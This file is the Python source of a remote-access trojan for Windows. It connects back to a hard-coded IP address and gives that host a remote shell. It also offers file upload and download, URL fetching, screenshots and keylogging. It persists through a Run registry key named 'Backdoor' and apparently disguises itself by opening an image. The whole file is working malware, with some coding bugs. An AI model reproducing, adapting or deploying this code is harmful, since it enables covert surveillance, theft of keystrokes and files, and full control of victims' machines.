#!/usr/bin/python
import base64
import json
import shutil
import socket
import subprocess
import os
import sys
import time
import threading
import keylogger

import mss
import requests


def reliable_send(data):
    jsondata = json.dumps(data)
    s.send(jsondata.encode())

def reliable_recv():
    data = ""
    while True:
        try:
            data = data + s.recv(1024).decode()
            return json.loads(data)
        except ValueError:
            continue

def download(url):
    get_response = requests.get(url)
    file_name = url.split("/")[-1]
    with open(file_name, "wb") as out_file:
        out_file.write(get_response.content)


def connection():
    while True:
        time.sleep(20)
        try:
            s.connect(("192.168.1.55", 54321))
            shell()
        except:
            connection()

def is_admin():
    global admin
    try:
        temp = os.listdir(os.sep.join([os.environ.get('SystemRoot', 'C:\Windows'), 'temp']))
    except:
        admin = "[!!] User Privileges!"
    else:
        admin = "[+] Admin Privileges!"

def screenshot():
    with mss() as sct:
        sct.shot()

def shell():
    while True:
        command = reliable_recv()

        if command == 'q':
            continue

        elif command == 'exit':
            break

        elif command[:7] == "sendall":
            subprocess.Popen(command[:8], shell=True)

        elif command == "help":
            help_options = '''                  download path       --> Download a file from target PC
                                upload path     --> Upload a file from target PC
                                get url         --> Download a url from target PC
                                start path      --> Start a path from target PC
                                screenshot      --> Take a screenshot of target PC
                                check           --> Check for the administrator privileges
                                keylog_start    --> Start a keylogging session
                                keylog_dump     --> Dump the keystrokes from keylogger
                                q               --> exit the reverse shell'''
            reliable_send(help_options)
        
        elif command[:2] == 'cd'and len(command) > 1:
            try:
                os.chdir(command[3:])
            except:
                continue

        elif command[:8] == "download" :
            with open(command[9:], "wb") as file:
                reliable_send(base64.b64decode(file.read()))

        elif command[:6] == "upload" :
            with open(command[7:], "wb") as file:
                file_data = reliable_recv()
                file.write(base64.b64decode(file_data))

        elif command[:3] == "get":
            try:
                download(command[4:])
                reliable_send("[+] Dowloaded File from specified URL")
            except:
                reliable_send("[!!] Failed to download that file]")

        elif command[:10] == "screenshot":
            try:
                screenshot()
                with open("monitor-1.png" , "rb") as screenshot:
                    reliable_send(base64.b64encode(screenshot.read()))
                os.remove("monitor-1.png")
            except:
                reliable_send("[!! Failed to take screenshot]")

        elif command[:5] == "start":
            try:
                subprocess.Popen(command[6:], shell=True)
                reliable_send("[+] Started")
            except:
                reliable_send("[!!] Failed to start")
                
        elif command[:5] == "check":
            try:
                is_admin()
            except:
                reliable_send("[!!] Cant perform the command]")

        elif command[:12] == "keylog_start":
            t1 = threading.Thread(target=keylogger.start())
            t1.start()

        elif command[:11] == "keylog_dump":
            fn = open(keylogger_path, "r")
            reliable_send(fn.read())

        else:
            proc = subprocess.Popen(command, shell=True,stdout=subprocess.PIPE,stderr=subprocess.PIPE,stdin=subprocess.PIPE)
            result = proc.stdout.read() + proc.stderr.read()
            reliable_send(result.decode())

keylogger_path = os.environ["appdata"] + "\\processmanager.txt"
location = os.environ["appdata"] + "\\windows32.exe"
if not os.path.exists(location):
    shutil.copyfile(sys.executable, location)
    subprocess.call('reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Backdoor /t REG_SZ /d "' + location + '"', shell=True)

    file_name = sys._MEIPASS + "image.jpg"
    try:
        subprocess.Popen(file_name, shell=True)
    except:
        number = 1
        number2 = 2
        number3 = number + number2


s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

connection()
shell()
s.close()